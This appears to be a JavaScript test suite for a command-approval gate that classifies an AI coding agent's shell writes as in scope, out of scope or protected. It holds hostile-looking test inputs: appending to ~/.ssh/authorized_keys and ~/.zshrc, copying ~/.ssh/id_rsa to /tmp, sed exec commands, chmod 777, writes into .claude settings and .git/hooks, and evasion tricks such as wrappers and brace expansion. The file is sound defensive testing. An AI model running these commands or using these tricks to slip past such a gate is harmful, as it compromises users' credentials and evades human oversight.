  S.it('a recursive rm through a dangling out-of-scope link is not in-scope-write', async () => {
    const crypto = require('node:crypto');
    const cwd = fs.mkdtempSync(path.join(os.tmpdir(), 'dangle-dangle-'));
    const probeTarget = `/opt/ctm-dangling-probe-${crypto.randomBytes(6).toString('hex')}`;
    try {
      fs.symlinkSync(probeTarget, path.join(cwd, 'lnk'));
      // `rm -rf lnk` itself is already caught by the leaf-symlink rule;
      // `rm -rf lnk/x` is the shape that only the dangling-link walk can catch
      // (x does not exist, so the leaf is not a symlink).
      const { d } = await probe('rm -rf lnk/x', { cwd });
      assert.notEqual(d.decidedBy, 'in-scope-write');
      assert.equal(d.pathScope, 'out_of_scope');
    } finally {
      fs.rmSync(cwd, { recursive: true, force: true });
    }
  });

  S.it('a recursive rm through a symlinked leaf (even under scratch) is out_of_scope, not in_scope', () => {
    const real = fs.mkdtempSync(path.join(os.tmpdir(), 'scope-b-real-'));
    const scratch = fs.mkdtempSync(path.join(os.tmpdir(), 'scope-b-scratch-')); // itself under the tmp in-scope root
    const link = path.join(scratch, 'lnk');
    try {
      fs.symlinkSync(real, link);
      const w = scopeOfClause(`rm -rf ${link}/`, { cwd: CWD2, home });
      assert.equal(w.worstWriteScope, 'out_of_scope');
    } finally {
      fs.unlinkSync(link);
      fs.rmSync(real, { recursive: true, force: true });
      fs.rmSync(scratch, { recursive: true, force: true });
    }
  });

  S.it('a cd earlier in the command fails closed on every later relative write target', async () => {
    // The literal `cd ~/.ssh` is now tracked, so the write resolves to the protected ssh rule.
    const { d, verifierCalls } = await probe('cd ~/.ssh && tee -a authorized_keys');
    assert.equal(d.decision, 'ask');
    assert.equal(d.reasonCode, 'protected_path_write');
    assert.equal(verifierCalls, 0);
  });

  S.it('a learned (non-explicit) rule does NOT bypass a protected-path pause', async () => {
    S.state.approvalRules = [{ id: 99, enabled: 1, pattern: '\\btee\\b', label: 'tee (learned)', risk_level: 'low' }];
    try {
      const { d, verifierCalls } = await probe('tee -a ~/.zshrc');
      assert.equal(d.decision, 'ask');
      assert.equal(d.reasonCode, 'protected_path_write');
      assert.equal(verifierCalls, 0);
    } finally {
      S.state.approvalRules = [];
    }
  });

  S.it('ANSI-C quoting / $1 / ~user / brace expansion / a leftover quote all fail closed (out_of_scope)', () => {
    for (const target of ["$'/Users/example/.zshrc'", '$1', '~example/.zshrc', '~+/../x', '{b,/etc/passwd}', '"a b"']) {
      assert.equal(classifyPath(target, { cwd: CWD2, home }), 'out_of_scope', target);
    }
  });

  S.it('a glued redirect (b>>~/.zshrc) still resolves the protected target', () => {
    const w = scopeOfClause('cp a b>>~/.zshrc', { cwd: CWD2, home });
    assert.equal(w.worstWriteScope, 'protected');
  });

  S.it('cp -t DIR / --target-directory=DIR is checked as the real destination', () => {
    assert.equal(scopeOfClause('cp -t ~/.ssh authorized_keys', { cwd: CWD2, home }).worstWriteScope, 'protected');
    assert.equal(scopeOfClause('cp --target-directory=/opt/unrelated-project k', { cwd: CWD2, home }).worstWriteScope, 'out_of_scope');
  });

  S.it('a sed script `w` command with a literal protected target fails closed even with -i and an in-scope file argument (superseded: the literal target is now extracted and scope-classified — protected wins — instead of the whole script being blanket-marked unverifiable)', () => {
    const w = scopeOfClause("sed -i 's/x/y/w ~/.zshrc' src/a.js", { cwd: CWD2, home });
    assert.equal(w.worstWriteScope, 'protected');
  });

  S.it('C8b: a sed `e` command (arbitrary exec, no file target) still fails closed as out_of_scope', () => {
    const w = scopeOfClause("sed -i '1e touch /tmp/pwn' src/a.js", { cwd: CWD2, home });
    assert.equal(w.worstWriteScope, 'out_of_scope');
  });

  S.it('protected wins over a devSafe regex match (cat/grep) and over the buggy bare-assignment skip', async () => {
    for (const cmd of ['cat x >> ~/.zshrc', 'grep x f > ~/.ssh/authorized_keys', 'X=1 tee -a ~/.zshrc']) {
      const { d, verifierCalls } = await probe(cmd);
      assert.equal(d.decision, 'ask', cmd);
      assert.equal(d.reasonCode, 'protected_path_write', cmd);
      assert.equal(verifierCalls, 0, cmd);
    }
  });

  S.it('case-insensitive APFS protected match (.CLAUDE, .Mcp.json, ~/.ZSHRC)', () => {
    assert.equal(classifyPath('.CLAUDE/settings.json', { cwd: CWD2, home }), 'protected');
    assert.equal(classifyPath('.Mcp.json', { cwd: CWD2, home }), 'protected');
    assert.equal(classifyPath(`${home}/.ZSHRC`, { cwd: CWD2, home }), 'protected');
  });

  S.it('rm --recursive (long form) is treated as recursive, same as -r/-R/-rf', () => {
    const w = scopeOfClause('rm --recursive /opt/unrelated-project/x', { cwd: CWD2, home });
    assert.equal(w.worstWriteScope, 'out_of_scope'); // outside scratch -> not rescued despite --recursive
  });

  S.it('chmod -R 777 / 0777 / a+rwx / go+w are never in-scope writes', () => {
    for (const mode of ['-R 777 .', '0777 src', 'a+rwx src', 'go+w src']) {
      assert.notEqual(scopeOfClause(`chmod ${mode}`, { cwd: CWD2, home }).worstWriteScope, 'in_scope');
    }
  });

  S.it('the transcript override is decided on the RESOLVED path, not raw target text (a non-transcript .jsonl stays overridable)', async () => {
    S.state.permRules = [{ rule: 'Bash(tee:*)', list_type: 'allow', scope: 'global', project: '__global__' }];
    try {
      const notTranscript = await probe('tee -a ../abc.jsonl');
      assert.equal(notTranscript.d.decision, 'allow');
      const transcript = await probe('tee -a ~/.claude/projects/-x/abc.jsonl');
      assert.equal(transcript.d.decision, 'ask');
      assert.equal(transcript.d.reasonCode, 'protected_path_write');
    } finally {
      S.state.permRules = [];
    }
  });

  S.it('a directory destination is protected with no trailing-slash requirement, including a project-local .claude subtree', () => {
    assert.equal(classifyPath(`${home}/.ssh`, { cwd: CWD2, home }), 'protected'); // bare dir, no trailing slash
    // a bare project directory under .claude/projects/** (no /memory suffix)
    // is protected by the claude-transcripts rule even without
    // the target existing on disk yet — a cp/mv INTO it must pause the same way.
    const w = scopeOfClause(`cp evil.jsonl ${home}/.claude/projects/-Users-x/`, { cwd: CWD2, home });
    assert.equal(w.worstWriteScope, 'protected');
    assert.equal(w.writes.find((x) => x.scope === 'protected').rule, 'claude-transcripts');
  });

  S.it('project-local loaded .claude entries and .git/hooks/** are protected', () => {
    assert.equal(classifyPath('.claude/hooks/x.sh', { cwd: CWD2, home }), 'protected');
    assert.equal(require('../../../lib/approval-scope').classifyPathDetailed('.claude/hooks/x.sh', { cwd: CWD2, home }).rule, 'claude-hooks');
    assert.equal(classifyPath('.git/hooks/pre-commit', { cwd: CWD2, home }), 'protected');
    assert.notEqual(classifyPath('.claude/worktrees/foo/x', { cwd: CWD2, home }), 'protected');
  });

  S.it('nice/exec/command/builtin wrappers still resolve the real head for protected detection', async () => {
    for (const cmd of ['nice -n 5 tee -a ~/.zshrc', 'exec tee -a ~/.zshrc', 'command tee -a ~/.zshrc']) {
      const w = scopeOfClause(cmd, { cwd: CWD2, home });
      assert.equal(w.worstWriteScope, 'protected', cmd);
    }
  });

  S.it('scope-table rows for worktreeRoot, additionalDirectories, generic /tmp, and tmpdir (not just cwd/claude-scoped tmp)', () => {
    assert.equal(classifyPath('sub/file.txt', { cwd: '/nonexistent-cwd-x', worktreeRoot: CWD2, home }), 'in_scope');
    assert.equal(classifyPath('/opt/allowed-extra-dir/file.txt', { cwd: CWD2, additionalDirectories: ['/opt/allowed-extra-dir'], home }), 'in_scope');
    assert.equal(classifyPath('/tmp/generic-file.txt', { cwd: CWD2, home }), 'in_scope');
    const customTmp = fs.mkdtempSync(path.join(os.tmpdir(), 'scope-x-tmpdir-'));
    try {
      assert.equal(classifyPath(path.join(customTmp, 'x'), { cwd: CWD2, tmpdir: customTmp, home }), 'in_scope');
    } finally {
      fs.rmSync(customTmp, { recursive: true, force: true });
    }
  });
});

// sed/awk/perl/ruby writes without -i, protected SOURCE vs protected WRITE, and an
// unknown cwd on the screen-scrape path that must never fall back to process.cwd().
S.describe('sed/awk/perl write detection', () => {
  const { classifyPath, scopeOfClause } = require('../../../lib/approval-scope');
  const CWD2 = '/Users/example-alice/ws/sample-web';

  async function probe(cmd, extra = {}) {
    S.state.settings.auto_approval_verifier_enabled = true;
    let verifierCalls = 0;
    const callModel = async () => { verifierCalls += 1; return '{"needsPermission": true, "reason": "probe"}'; };
    try {
      const d = await S.decideApproval({ ...S.ctx(cmd), cwd: CWD2, ...extra }, S.SESSION, { callModel });
      return { d, verifierCalls };
    } finally {
      S.state.settings.auto_approval_verifier_enabled = false;
    }
  }

  S.it('F1: a sed w/e script write is caught with NO -i (previously only checked when -i was present)', async () => {
    const { d, verifierCalls } = await probe("sed -n 's/x/y/w ~/.zshrc' src/a.js");
    assert.equal(d.decision, 'ask');
    assert.equal(d.reasonCode, 'protected_path_write');
    assert.equal(verifierCalls, 0); // protected wins unconditionally, before the verifier is ever asked
  });

  S.it('F1: an awk program writing via > to a protected path is caught even with no shell-level redirect', () => {
    const w = scopeOfClause(`awk '{print > "${'~/.zshrc'}"}' src/a.js`, { cwd: CWD2, home: require('node:os').homedir() });
    assert.equal(w.worstWriteScope, 'protected');
  });

  S.it('F1: perl -i / ruby -i record their edited file as a write (protected wins)', async () => {
    for (const cmd of ["perl -i -pe 's/a/b/' ~/.zshrc", "ruby -i -pe 'gsub(/a/,\"b\")' ~/.zshrc"]) {
      const { d, verifierCalls } = await probe(cmd);
      assert.equal(d.decision, 'ask', cmd);
      assert.equal(d.reasonCode, 'protected_path_write', cmd);
      assert.equal(verifierCalls, 0, cmd);
    }
  });

  S.it('F2: cp from a protected SOURCE is out_of_scope (verifier), never a silent in-scope write', async () => {
    const { d, verifierCalls } = await probe('cp ~/.ssh/id_rsa /tmp/x');
    assert.equal(d.decision, 'ask');
    assert.equal(d.decidedBy, 'verifier');
    assert.equal(verifierCalls, 1);
  });

  S.it('F2: cp from a protected source is out_of_scope, NOT a forced protected_path_write pause', () => {
    const w = scopeOfClause('cp ~/.ssh/id_rsa /tmp/x', { cwd: CWD2, home: require('node:os').homedir() });
    assert.equal(w.worstWriteScope, 'out_of_scope');
  });

  S.it('F2: mv OF a protected source is still a protected write (mv is the documented exception)', () => {
    const w = scopeOfClause('mv ~/.ssh/id_rsa /tmp/x', { cwd: CWD2, home: require('node:os').homedir() });
    assert.equal(w.worstWriteScope, 'protected');
  });

  S.it('F2: ln pointing AT a protected source is out_of_scope, not a forced pause', () => {
    const w = scopeOfClause('ln -s ~/.ssh/id_rsa /tmp/link', { cwd: CWD2, home: require('node:os').homedir() });
    assert.equal(w.worstWriteScope, 'out_of_scope');
  });

  S.it('F2: tee reading FROM a protected source via `<` is out_of_scope', () => {
    const w = scopeOfClause('tee /tmp/out < ~/.ssh/id_rsa', { cwd: CWD2, home: require('node:os').homedir() });
    assert.equal(w.worstWriteScope, 'out_of_scope');
  });

  S.it('F3: a RELATIVE target with unknown cwd is out_of_scope (never resolved against process.cwd())', () => {
    assert.equal(classifyPath('src/a.js', {}), 'out_of_scope');
  });

  S.it('F3: the screen-scrape path (no context.cwd, no session.cwd) does not silently in-scope-write-allow a relative target against process.cwd()', async () => {
    S.state.settings.auto_approval_verifier_enabled = true;
    let verifierCalls = 0;
    const callModel = async () => { verifierCalls += 1; return '{"needsPermission": true, "reason": "probe"}'; };
    try {
      // Neither context.cwd nor session.cwd is set — simulates
      // classifyProviderInteraction's screen-scrape path, which never has a cwd.
      const d = await S.decideApproval(S.ctx('tee -a src/a.js'), { title: 'no cwd session' }, { callModel });
      // Without a known cwd, an unresolved relative target can't be proven
      // in-scope: it must fall through to the verifier, not auto-allow.
      assert.equal(d.decision, 'ask');
      assert.equal(d.decidedBy, 'verifier');
      assert.equal(verifierCalls, 1);
    } finally {
      S.state.settings.auto_approval_verifier_enabled = false;
    }
  });

  S.it('F3: an out_of_scope classification (unknown cwd) does NOT demote a devSafe-routed clause — devSafe still stays low', async () => {
    let verifierCalls = 0;
    const callModel = async () => { verifierCalls += 1; return '{"needsPermission": false, "reason": "safe"}'; };
    S.state.settings.auto_approval_verifier_enabled = true;
    try {
    const d = await S.decideApproval({ ...S.ctx('mkdir -p x'), cwd: undefined }, { title: 'no cwd session' }, { callModel });
    assert.equal(d.decision, 'allow');
    assert.equal(d.decidedBy, 'auto');
    assert.equal(d.riskLevel, 'low');
    assert.equal(verifierCalls, 0);
    } finally {
      S.state.settings.auto_approval_verifier_enabled = false;
    }
  });
});